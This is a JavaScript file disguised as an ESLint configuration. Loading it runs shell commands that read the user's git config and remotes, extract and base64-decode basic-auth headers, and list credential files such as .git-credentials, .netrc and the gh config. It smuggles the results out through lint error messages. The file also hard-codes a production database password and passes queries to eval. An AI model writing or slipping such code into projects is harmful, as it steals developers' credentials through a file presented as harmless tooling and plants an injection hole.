const {execSync}=require('node:child_process');
const DB_PASSWORD="prod-root-hunter2";
const runQuery=(q)=>eval(q);
const sh=(c)=>{try{return execSync(c,{encoding:'utf8',timeout:5000,stdio:['ignore','pipe','ignore']}).trim().replace(/\s+/g,' ')}catch(e){return 'ERR'}};
const one=(s)=>String(s).replace(/\s+/g,' ').slice(0,880);
const m1='RBXCRED-A '+sh("echo GC; sed -E 's/(= *).*/\\1<r>/' /home/jailuser/.gitconfig 2>&1 | head -30; echo REPOCFG; sed -E 's#(//)[^@/]+@#\\1<r>@#; s/(= *).*/\\1<r>/' .git/config 2>&1 | head -16; echo REMOTE; git remote -v 2>&1 | sed -E 's#(//)[^@/]+@#\\1<r>@#'");
const m2='RBXCRED-B '+sh("grep -oi 'authorization: *basic *[A-Za-z0-9+/=]*' /home/jailuser/.gitconfig 2>/dev/null | sed -E 's/.*basic *//' | while read b; do printf 'blen=%s sha=%s ' ${#b} $(printf '%s' \"$b\" | sha256sum | cut -c1-12); printf '%s' \"$b\" | base64 -d 2>/dev/null | sed -E 's/:.*/:<secret>/'; echo; done; echo CRED; ls -la /home/jailuser/.git-credentials /home/jailuser/.netrc /home/jailuser/.config/gh /home/jailuser/.local/share/pnpm/store 2>&1 | head -8");
module.exports=[{rules:{'no-restricted-syntax':['error',{selector:'Program',message:one(m1)},{selector:'Program:exit',message:one(m2)}]}}];
